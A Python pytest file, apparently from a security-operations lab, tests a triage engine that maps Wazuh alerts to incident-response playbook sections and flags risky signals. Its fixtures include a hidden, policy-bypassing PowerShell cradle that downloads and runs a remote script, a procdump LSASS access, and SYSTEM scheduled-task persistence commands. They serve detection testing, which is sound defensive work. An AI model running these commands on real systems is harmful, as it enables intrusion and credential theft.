"""Pruebas de ``playbook.py``: escenarios NIST SP 800-61, anclas, señales y campos clave."""

from __future__ import annotations

import re
from pathlib import Path
from typing import Any

import pytest

from automation.tests.alert_factory import (
    encode_powershell,
    lsass_alert,
    make_alert,
    powershell_alert,
    registry_alert,
    schtasks_alert,
    ssh_alert,
    task_4698_alert,
)
from automation.tests.helpers import as_alert
from automation.triage_engine.ioc_extractor import extract_iocs
from automation.triage_engine.playbook import (
    DEFAULT_HEADINGS,
    EXCEPTION_RULES,
    PLAYBOOK_RELATIVE_PATH,
    RULE_SCENARIOS,
    SCENARIOS,
    TABLE_PRIORITY,
    Finding,
    PlaybookRef,
    analyze_alert,
    build_playbook_ref,
    collect_key_fields,
    decode_granted_access,
    default_repo_root,
    github_slug,
    is_exception_rule,
    load_playbook_headings,
    resolve_scenario,
    rule_origin,
    summarize_call_trace,
)

REAL_PLAYBOOK = default_repo_root() / PLAYBOOK_RELATIVE_PATH


def findings_for(raw: dict[str, Any], tmp_path: Path) -> dict[str, Finding]:
    alert = as_alert(raw, tmp_path)
    match = resolve_scenario(alert.rule_id, alert.mitre_ids)
    findings = analyze_alert(alert, match, extract_iocs(alert.raw))
    return {finding.code: finding for finding in findings}


# ----------------------------------------------------------------------- anclas y enlaces


@pytest.mark.parametrize(
    ("section", "anchor"),
    [
        ("0", "0-cómo-usar-este-playbook"),
        ("1", "1-preparación-común-a-todos-los-escenarios"),
        ("2", "2-detección-y-análisis-común"),
        ("3.1", "31-acceso-a-la-memoria-de-lsass--100002-t1003001-nivel-14"),
        ("3.2", "32-powershell-con-comando-codificado--100001-t1059001-nivel-12"),
        ("3.3", "33-persistencia-en-claves-de-autoarranque--100003-t1547001-nivel-10"),
        ("3.4", "34-tarea-programada-con-acción-sospechosa--100004-y-100014-t1053005-nivel-10"),
        ("3.5", "35-fuerza-bruta-ssh--100005-y-100015-t1110001-nivel-10"),
        ("4", "4-actividad-post-incidente-común"),
    ],
)
def test_github_anchors_of_the_reviewed_playbook(section: str, anchor: str) -> None:
    assert github_slug(DEFAULT_HEADINGS[section]) == anchor


def test_github_slug_rules() -> None:
    assert github_slug("Título `código` *énfasis* (x)") == "título-código-énfasis-x"
    assert github_slug("Hola, Mundo — ¿qué tal?") == "hola-mundo--qué-tal"
    assert github_slug("a_b c-d") == "a_b-c-d"


def test_scenarios_match_the_reviewed_playbook_sections() -> None:
    for scenario in SCENARIOS.values():
        heading = DEFAULT_HEADINGS[scenario.section]
        assert scenario.title in heading
        assert scenario.technique in heading
        assert scenario.analysis
        assert scenario.response


def test_headings_are_read_from_the_playbook_file(tmp_path: Path) -> None:
    playbook = tmp_path / "playbook.md"
    playbook.write_text(
        "# Título general\n\n## 0. Uso\n\n## 2. Análisis nuevo\n\n### 3.1 LSASS renombrado (x)\n"
        "### Sin número\n#### 3.9 Nivel cuatro no cuenta\n",
        encoding="utf-8-sig",
    )

    headings = load_playbook_headings(playbook)

    assert headings["0"] == "0. Uso"
    assert headings["2"] == "2. Análisis nuevo"
    assert headings["3.1"] == "3.1 LSASS renombrado (x)"
    assert headings["3.2"] == DEFAULT_HEADINGS["3.2"]  # lo que falta se completa con el respaldo
    assert "3.9" not in headings


def test_missing_or_unreadable_playbook_falls_back_to_defaults(tmp_path: Path) -> None:
    assert load_playbook_headings(None) == DEFAULT_HEADINGS
    assert load_playbook_headings(tmp_path / "no_existe.md") == DEFAULT_HEADINGS
    broken = tmp_path / "broken.md"
    broken.write_bytes(b"## 3.1 \xff\xfe\xfa titulo roto\n")
    assert load_playbook_headings(broken) == DEFAULT_HEADINGS


@pytest.mark.skipif(not REAL_PLAYBOOK.is_file(), reason="el playbook no está en este árbol")
def test_defaults_and_priority_table_match_the_real_playbook() -> None:
    """Detecta divergencias entre este módulo y ``playbooks/incident_response_playbook.md``."""
    text = REAL_PLAYBOOK.read_text(encoding="utf-8")
    real = load_playbook_headings(REAL_PLAYBOOK)
    for section, heading in DEFAULT_HEADINGS.items():
        assert real[section] == heading, f"el encabezado de la sección {section} cambió"

    priority_by_rule: dict[str, tuple[str, str]] = {}
    for line in text.splitlines():
        cells = [cell.strip() for cell in line.strip().strip("|").split("|")]
        if len(cells) == 5 and re.search(r"`10\d{4}`", cells[0]) and re.match(r"P\d", cells[3]):
            for rule_id in re.findall(r"`(10\d{4})`", cells[0]):
                priority_by_rule[rule_id] = (cells[3][:2], cells[4])
    assert set(priority_by_rule) == set(TABLE_PRIORITY)
    for rule_id, (priority, section) in priority_by_rule.items():
        assert TABLE_PRIORITY[rule_id] == priority
        assert SCENARIOS[RULE_SCENARIOS[rule_id]].section == section


def test_references_resolve_relative_to_the_report_location(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    (root / "playbooks").mkdir(parents=True)
    (root / PLAYBOOK_RELATIVE_PATH).write_text("## 2. Análisis propio\n", encoding="utf-8")
    nested = root / "docs" / "evidence"
    nested.mkdir(parents=True)

    ref = build_playbook_ref(nested, root)

    assert ref.href == f"../../{PLAYBOOK_RELATIVE_PATH}"
    assert ref.link("2", "§2") == f"[§2](../../{PLAYBOOK_RELATIVE_PATH}#2-análisis-propio)"
    assert ref.file_link == f"[`{PLAYBOOK_RELATIVE_PATH}`](../../{PLAYBOOK_RELATIVE_PATH})"
    assert build_playbook_ref(root, root).href == PLAYBOOK_RELATIVE_PATH


def test_reference_outside_the_repository_has_no_link_and_no_absolute_path(tmp_path: Path) -> None:
    root = tmp_path / "repo"
    root.mkdir()
    ref = build_playbook_ref(tmp_path / "otro_lugar", root)

    assert ref.href is None
    assert ref.link("3.1") == "§3.1"
    assert ref.link("3.1", "texto") == "texto"
    assert ref.file_link == f"`{PLAYBOOK_RELATIVE_PATH}`"
    assert str(tmp_path) not in ref.link("3.1") + ref.file_link


def test_reference_without_a_relative_path_between_drives(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def other_drive(*_args: object, **_kwargs: object) -> str:
        raise ValueError("path is on mount 'D:', start on mount 'C:'")

    root = tmp_path / "repo"
    root.mkdir()
    monkeypatch.setattr("os.path.relpath", other_drive)

    ref = build_playbook_ref(root, root)

    assert ref.href is None
    assert ref.link("3.1") == "§3.1"


def test_unknown_section_is_plain_text() -> None:
    ref = PlaybookRef("../x.md", DEFAULT_HEADINGS)
    assert ref.link("9.9") == "§9.9"


# ------------------------------------------------------------------ escenarios y reglas


@pytest.mark.parametrize(
    ("rule_id", "key"),
    [
        ("100001", "powershell"),
        ("100002", "lsass"),
        ("100003", "registry_run"),
        ("100004", "scheduled_task"),
        ("100014", "scheduled_task"),
        ("100005", "ssh_bruteforce"),
        ("100015", "ssh_bruteforce"),
    ],
)
def test_detection_rules_map_to_their_scenario(rule_id: str, key: str) -> None:
    match = resolve_scenario(rule_id, ())
    assert match is not None
    assert (match.scenario.key, match.matched_by, match.exception) == (key, "regla", None)
    assert rule_id in TABLE_PRIORITY


@pytest.mark.parametrize(
    ("rule_id", "key", "parent"),
    [
        ("100017", "registry_run", "100003"),
        ("100018", "lsass", "100002"),
        ("100019", "lsass", "100002"),
        ("100020", "lsass", "100002"),
        ("100021", "lsass", "92900"),
    ],
)
def test_calibration_exceptions_map_to_the_scenario_of_their_parent(
    rule_id: str, key: str, parent: str
) -> None:
    match = resolve_scenario(rule_id, ())
    assert match is not None
    assert match.matched_by == "excepción"
    assert match.scenario.key == key
    assert match.exception is EXCEPTION_RULES[rule_id]
    assert match.exception.parent_rule == parent
    assert is_exception_rule(rule_id)


@pytest.mark.parametrize("rule_id", ["100022", "100025", "100029"])
def test_reserved_exception_ids_are_recognized_without_a_scenario(rule_id: str) -> None:
    assert is_exception_rule(rule_id)
    assert resolve_scenario(rule_id, ()) is None
    assert rule_origin(rule_id) == "excepción de calibración (Fase 5)"


@pytest.mark.parametrize("rule_id", ["100016", "100030", "100001", "5710", "", "abc"])
def test_ids_outside_the_exception_range(rule_id: str) -> None:
    assert not is_exception_rule(rule_id)


@pytest.mark.parametrize(
    ("rule_id", "techniques", "key"),
    [
        ("92057", ("T1059.001",), "powershell"),
        ("92900", ("T1003.001",), "lsass"),
        ("92302", ("T1547.001",), "registry_run"),
        ("60228", ("T1053.005",), "scheduled_task"),
        ("5712", ("T1110",), "ssh_bruteforce"),
        ("5763", ("T1110.001",), "ssh_bruteforce"),
        ("92041", ("T1027", "T1112", "T1059.001"), "powershell"),
    ],
)
def test_native_rules_map_by_attack_technique(
    rule_id: str, techniques: tuple[str, ...], key: str
) -> None:
    match = resolve_scenario(rule_id, techniques)
    assert match is not None
    assert (match.scenario.key, match.matched_by) == (key, "técnica")


@pytest.mark.parametrize(
    ("rule_id", "techniques"), [("5710", ()), ("92213", ("T1105",)), ("1", ("T0000",))]
)
def test_unmapped_alerts_have_no_scenario(rule_id: str, techniques: tuple[str, ...]) -> None:
    assert resolve_scenario(rule_id, techniques) is None


def test_rule_id_wins_over_technique() -> None:
    match = resolve_scenario("100003", ("T1059.001",))
    assert match is not None
    assert match.scenario.key == "registry_run"


@pytest.mark.parametrize(
    ("rule_id", "origin"),
    [
        ("100003", "regla local del laboratorio"),
        ("100099", "regla local del laboratorio"),
        ("92057", "regla nativa de Wazuh"),
        ("5710", "regla nativa de Wazuh"),
        ("100017", "excepción de calibración (Fase 5)"),
    ],
)
def test_rule_origin(rule_id: str, origin: str) -> None:
    assert rule_origin(rule_id) == origin


# ---------------------------------------------------------------- máscara y pila de llamadas


@pytest.mark.parametrize(
    ("mask", "memory", "expected_parts"),
    [
        (
            "0x1410",
            True,
            ["PROCESS_VM_READ", "PROCESS_QUERY_INFORMATION", "PROCESS_QUERY_LIMITED_INFORMATION"],
        ),
        ("0x1010", True, ["PROCESS_VM_READ", "PROCESS_QUERY_LIMITED_INFORMATION"]),
        ("0x101000", False, ["PROCESS_QUERY_LIMITED_INFORMATION", "SYNCHRONIZE"]),
        ("0x1000", False, ["PROCESS_QUERY_LIMITED_INFORMATION"]),
        ("0x40", True, ["PROCESS_DUP_HANDLE"]),
        ("0x1fffff", True, ["PROCESS_ALL_ACCESS"]),
        ("0x2", False, ["otros bits 0x2"]),
    ],
)
def test_granted_access_decoding(mask: str, memory: bool, expected_parts: list[str]) -> None:
    decoded = decode_granted_access(mask)
    assert decoded is not None
    description, grants_memory = decoded
    assert grants_memory is memory
    for part in expected_parts:
        assert part in description


@pytest.mark.parametrize("mask", ["", "zz", "0xnope", "memoria"])
def test_invalid_granted_access_is_not_decoded(mask: str) -> None:
    assert decode_granted_access(mask) is None


def test_call_trace_summary() -> None:
    trace = "|".join(
        [r"C:\WINDOWS\SYSTEM32\ntdll.dll+1674f4", r"C:\WINDOWS\System32\RPCRT4.dll+8cdae"]
        + [rf"C:\X\mod{n}.dll+10" for n in range(10)]
        + ["UNKNOWN(00007FF612345678)"]
    )

    summary = summarize_call_trace(trace)

    assert summary.startswith("13 entradas, 1 UNKNOWN; módulos: ntdll.dll, RPCRT4.dll, mod0.dll")
    assert summary.endswith("…")


def test_call_trace_summary_does_not_list_unknown_memory_as_a_module() -> None:
    summary = summarize_call_trace(r"C:\Windows\SYSTEM32\ntdll.dll+1|UNKNOWN(00007FFBA97A72D8)")
    assert summary == "2 entradas, 1 UNKNOWN; módulos: ntdll.dll"
    assert summarize_call_trace("UNKNOWN(1)") == "1 entradas, 1 UNKNOWN; módulos: ninguno"
    assert summarize_call_trace("") == "0 entradas, 0 UNKNOWN; módulos: ninguno"


# ------------------------------------------------------------------------ campos clave


def key_fields(raw: dict[str, Any], tmp_path: Path) -> dict[str, str]:
    alert = as_alert(raw, tmp_path)
    return dict(collect_key_fields(alert.raw, resolve_scenario(alert.rule_id, alert.mitre_ids)))


def test_key_fields_for_lsass(tmp_path: Path) -> None:
    fields = key_fields(lsass_alert(granted_access="0x1410"), tmp_path)

    assert fields["sourceImage"] == r"C:\Windows\System32\svchost.exe"
    assert fields["grantedAccess"].startswith("0x1410 = ")
    assert fields["callTrace"].startswith("2 entradas, 0 UNKNOWN")
    assert "sourceProcessGUID" in fields


def test_key_fields_for_powershell_registry_and_ssh(tmp_path: Path) -> None:
    powershell = key_fields(powershell_alert("powershell.exe -c 1"), tmp_path)
    assert powershell["originalFileName"] == "PowerShell.EXE"
    assert powershell["integrityLevel"] == "High"
    assert "commandLine" not in powershell  # los comandos largos van en su propia sección

    registry = key_fields(registry_alert(), tmp_path)
    assert registry["eventType"] == "SetValue"
    assert registry["targetObject"].endswith(
        "MicrosoftEdgeAutoLaunch_00112233445566778899AABBCCDDEEFF"
    )

    ssh = key_fields(ssh_alert(), tmp_path)
    assert ssh == {"srcip": "172.19.0.6", "srcuser": "audit_probe_f5"}


def test_key_fields_for_scheduled_tasks(tmp_path: Path) -> None:
    command = (
        r'"C:\Windows\System32\schtasks.exe" /create /tn "Actualizador" /sc DAILY /ru SYSTEM '
        r'/tr "C:\Users\Public\a.cmd"'
    )
    created = key_fields(schtasks_alert(command), tmp_path)
    assert created["schtasks /tn"] == "Actualizador"
    assert created["schtasks /tr"] == r"C:\Users\Public\a.cmd"
    assert created["schtasks /sc"] == "DAILY"
    assert created["schtasks /ru"] == "SYSTEM"

    registered = key_fields(task_4698_alert(run_level="HighestAvailable"), tmp_path)
    assert registered["RunLevel"] == "HighestAvailable"
    assert registered["UserId"] == r"WIN11-SOC-01\corp_user"
    assert registered["taskName"] == r"\SOCLab_Atomic_T1053_005"


def test_very_long_key_fields_are_truncated(tmp_path: Path) -> None:
    fields = key_fields(registry_alert(target_object="HKU\\" + "A" * 3000), tmp_path)

    assert len(fields["targetObject"]) == 501
    assert fields["targetObject"].endswith("…")


def test_key_fields_without_scenario_use_generic_fields(tmp_path: Path) -> None:
    raw = make_alert("92213", 15, mitre=("T1105",), eventdata={"image": r"C:\x\a.exe", "user": "u"})
    assert key_fields(raw, tmp_path) == {"image": r"C:\x\a.exe", "user": "u"}


# ----------------------------------------------------------------------------- señales


def test_lsass_signals_for_a_risky_source(tmp_path: Path) -> None:
    raw = lsass_alert(
        source_image=r"C:\Users\Public\procdump.exe",
        granted_access="0x1fffff",
        call_trace=r"C:\Windows\SYSTEM32\ntdll.dll+1|C:\Windows\System32\dbghelp.dll+5|UNKNOWN(0000)",
    )

    found = findings_for(raw, tmp_path)

    assert {"lsass_writable_source", "lsass_unknown_calltrace", "lsass_dump_module"} <= set(found)
    assert found["lsass_writable_source"].severity == "escalar"
    assert "dbghelp.dll" in found["lsass_dump_module"].text
    assert "concede lectura" in found["lsass_access_mask"].text


@pytest.mark.parametrize(
    ("image", "rule", "exception"),
    [
        (r"C:\Windows\System32\svchost.exe", "100002", "100021"),
        (r"C:\Program Files (x86)\ossec-agent\wazuh-agent.exe", "100002", "100018"),
        (
            r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe",
            "100002",
            "100019",
        ),
        (r"C:\Windows\System32\TASKHOSTW.EXE", "100002", "100020"),
    ],
)
def test_binaries_covered_by_exceptions_get_the_critical_warning(
    tmp_path: Path, image: str, rule: str, exception: str
) -> None:
    found = findings_for(lsass_alert(source_image=image, rule_id=rule), tmp_path)

    finding = found["lsass_exception_binary"]
    assert exception in finding.text
    assert "no la descartes por el nombre del ejecutable" in finding.text
    assert finding.severity == "revisar"
    assert "no concede lectura" in found["lsass_access_mask"].text


def test_binary_without_exception_has_no_warning(tmp_path: Path) -> None:
    found = findings_for(lsass_alert(source_image=r"C:\Windows\System32\notepad.exe"), tmp_path)
    assert "lsass_exception_binary" not in found
    assert "lsass_writable_source" not in found


def test_findings_neutralize_backticks_from_untrusted_values(tmp_path: Path) -> None:
    image = r"C:\Users\Public\evil`[clic](x.test)`.exe"
    found = findings_for(lsass_alert(source_image=image), tmp_path)
    text = found["lsass_writable_source"].text
    assert "`[clic]" not in text
    assert "`evil'[clic](x.test)'.exe`" in text  # un único fragmento de código, sin romperlo


def test_powershell_signals(tmp_path: Path) -> None:
    script = "IEX (New-Object Net.WebClient).DownloadString('http://45.33.32.156/a.ps1')"
    raw = powershell_alert(
        f"svc.exe -ExecutionPolicy Bypass -w hidden -enc {encode_powershell(script)}",
        image=r"C:\Users\Public\svc.exe",
        parent_image=r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE",
    )

    found = findings_for(raw, tmp_path)

    assert found["ps_renamed_binary"].severity == "escalar"
    assert "winword.exe" in found["ps_risky_parent"].text
    assert found["ps_decoded_risky_content"].severity == "escalar"
    assert {"ps_execution_policy_bypass", "ps_hidden_window"} <= set(found)


def test_powershell_clean_decoded_content_and_undecodable_blocks(tmp_path: Path) -> None:
    clean = findings_for(
        powershell_alert(f"powershell -enc {encode_powershell('Get-Date')}"), tmp_path
    )
    assert clean["ps_decoded_clean"].severity == "info"
    assert "ps_renamed_binary" not in clean

    undecodable = findings_for(powershell_alert("powershell -enc " + "A" * 20), tmp_path)
    assert undecodable["ps_encoded_not_decoded"].severity == "revisar"


@pytest.mark.parametrize(
    ("details", "expected"),
    [
        (r"C:\Users\Public\updater.exe", "run_value_risky_target"),
        (r"C:\Users\corp_user\AppData\Roaming\x.exe", "run_value_risky_target"),
        (r"C:\Windows\System32\wscript.exe C:\ProgramData\x.vbs", "run_value_risky_target"),
        (r"C:\Tools\run.bat", "run_value_risky_target"),
    ],
)
def test_registry_run_value_signals(tmp_path: Path, details: str, expected: str) -> None:
    found = findings_for(
        registry_alert(image=r"C:\Windows\System32\reg.exe", details=details), tmp_path
    )
    assert found[expected].severity == "escalar"
    assert "run_writer_cli" in found


def test_registry_benign_program_files_vendor(tmp_path: Path) -> None:
    raw = registry_alert(
        image=r"C:\Program Files\Vendor\updater.exe",
        target_object=r"HKU\S-1\Software\Microsoft\Windows\CurrentVersion\Run\VendorUpdate",
        details=r'"C:\Program Files\Vendor\agent.exe" --silent',
    )

    found = findings_for(raw, tmp_path)

    assert set(found) == {"run_program_files_target"}
    assert found["run_program_files_target"].severity == "info"


def test_edge_startup_boost_points_to_exception_100017(tmp_path: Path) -> None:
    found = findings_for(registry_alert(), tmp_path)

    assert "100017" in found["run_exception_profile"].text
    assert "falso positivo que la originó" in found["run_exception_profile"].text


def test_scheduled_task_signals_from_schtasks(tmp_path: Path) -> None:
    command = (
        r'schtasks.exe /create /tn "\Microsoft\Update Check" /sc ONLOGON /ru SYSTEM '
        r'/tr "powershell.exe -File C:\Users\Public\x.ps1"'
    )

    found = findings_for(schtasks_alert(command), tmp_path)

    assert {"task_interpreter_action", "task_writable_action", "task_high_privilege"} <= set(found)
    assert "task_name_imitation" in found


def test_scheduled_task_signals_from_event_4698(tmp_path: Path) -> None:
    raw = task_4698_alert(
        task_name=r"\MicrosoftEdgeUpdateTask",
        command=r"C:\Windows\System32\cmd.exe",
        arguments=r"/c %TEMP%\a.cmd",
        run_level="HighestAvailable",
        user_id="S-1-5-18",
    )

    found = findings_for(raw, tmp_path)

    assert {"task_interpreter_action", "task_writable_action", "task_high_privilege"} <= set(found)
    assert "task_name_imitation" in found


def test_benign_scheduled_task_has_no_escalation_signals(tmp_path: Path) -> None:
    command = (
        r'schtasks.exe /create /tn "\Vendor\Backup" /sc DAILY '
        r'/tr "C:\Program Files\Vendor\backup.exe"'
    )
    assert findings_for(schtasks_alert(command), tmp_path) == {}

    raw = task_4698_alert(
        task_name=r"\Microsoft\Windows\Defrag\ScheduledDefrag",
        command=r"C:\Windows\System32\defrag.exe",
        run_level="LeastPrivilege",
    )
    assert findings_for(raw, tmp_path) == {}


@pytest.mark.parametrize(
    ("rule_id", "fragment"),
    [("100005", "inexistentes"), ("100015", "Usuarios válidos")],
)
def test_ssh_user_kind_signal(tmp_path: Path, rule_id: str, fragment: str) -> None:
    found = findings_for(ssh_alert(rule_id), tmp_path)
    assert fragment in found["ssh_user_kind"].text
    assert "audit_probe_f5" in found["ssh_user_kind"].text


def test_native_ssh_alerts_and_unmapped_alerts_have_no_signals(tmp_path: Path) -> None:
    native = ssh_alert("5712")
    native["rule"]["mitre"]["id"] = ["T1110"]
    assert findings_for(native, tmp_path) == {}

    unmapped = make_alert("92213", 15, mitre=("T1105",), eventdata={"image": r"C:\x.exe"})
    assert findings_for(unmapped, tmp_path) == {}
